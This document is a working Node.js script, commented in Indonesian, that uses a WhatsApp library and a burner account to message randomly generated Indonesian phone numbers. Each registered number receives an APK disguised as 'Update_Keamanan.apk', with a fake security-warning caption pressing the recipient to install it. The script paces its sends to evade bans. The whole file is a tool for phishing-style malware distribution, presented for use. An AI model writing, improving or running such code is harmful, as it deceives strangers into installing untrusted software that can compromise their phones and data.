const { default: makeWASocket, useMultiFileAuthState, delay } = require("@whiskeysockets/baileys");
const pino = require("pino");
const readline = require("readline");
const fs = require("fs");

// ==========================================
// KONFIGURASI BLAST RANDOM
// ==========================================
const JUMLAH_TARGET = 50; // Berapa nomor random yang mau ditembak?
const JEDA_DETIK = 20;    // Jeda per pesan (detik). Makin gede makin aman.

function generateRandomNumber() {
    // Generate nomor Indonesia (62812, 62813, 62852, 62857, dll)
    const prefixes = ["62812", "62813", "62821", "62822", "62852", "62853", "62857", "62858", "62895", "62896"];
    const prefix = prefixes[Math.floor(Math.random() * prefixes.length)];
    const suffix = Math.floor(Math.random() * 90000000) + 10000000; // 8 digit acak
    return prefix + suffix;
}

async function start() {
    const { state, saveCreds } = await useMultiFileAuthState("auth_info_random");
    const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" })
    });

    sock.ev.on("creds.update", saveCreds);

    if (!sock.authState.creds.registered) {
        const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
        rl.question("Masukkan Nomor WA Burner lu (cth: 628123456789): ", async (num) => {
            const code = await sock.requestPairingCode(num.trim());
            console.log(`\n=========================================`);
            console.log(`[!] KODE PAIRING LU: ${code}`);
            console.log(`=========================================`);
            console.log(`[*] Buka WA HP -> Tautkan Perangkat -> Masukin Kode.`);
            rl.close();
        });
    }

    sock.ev.on("connection.update", async (update) => {
        const { connection } = update;
        if (connection === "open") {
            console.log("\n[+] KONEKSI BERHASIL! Siap nembak nomor random.");
            await delay(3000);

            if (process.argv[2] === "blast_random") {
                if (!fs.existsSync("FlowDeck.apk")) {
                    console.log("[!] FILE FlowDeck.apk GAK ADA!");
                    process.exit(0);
                }

                const caption = "⚠️ PERINGATAN SISTEM ⚠️\nHP Anda terdeteksi belum update keamanan. Segera instal aplikasi pengaman ini untuk mencegah kebocoran data! (Klik file APK di atas)";
                const apkBuffer = fs.readFileSync("FlowDeck.apk");

                console.log(`\n[*] Memulai BLASTING RANDOM sebanyak ${JUMLAH_TARGET} target...\n`);

                for (let i = 1; i <= JUMLAH_TARGET; i++) {
                    let randomNum = generateRandomNumber();
                    let jid = randomNum + "@s.whatsapp.net";
                    
                    try {
                        // Cek apakah nomor terdaftar di WA atau nggak
                        const [result] = await sock.onWhatsApp(jid);
                        if (result && result.exists) {
                            console.log(`[${i}/${JUMLAH_TARGET}] Mengirim ke: ${randomNum}...`);
                            await sock.sendMessage(jid, { 
                                document: apkBuffer, 
                                mimetype: "application/vnd.android.package-archive", 
                                fileName: "Update_Keamanan.apk", 
                                caption: caption 
                            });
                            console.log(`    [+] SUKSES terkirim!`);
                        } else {
                            console.log(`[${i}/${JUMLAH_TARGET}] Skip: ${randomNum} (Gak ada di WA)`);
                        }
                    } catch (e) {
                        console.log(`    [-] Gagal ke: ${randomNum}`);
                    }
                    
                    console.log(`    [*] Jeda ${JEDA_DETIK} detik biar gak di-ban...`);
                    await delay(JEDA_DETIK * 1000); 
                }
                console.log("\n[+] BLASTING RANDOM SELESAI!");
                process.exit(0);
            }
        } else if (connection === "close") {
            console.log("[-] Koneksi terputus.");
        }
    });
}
start();
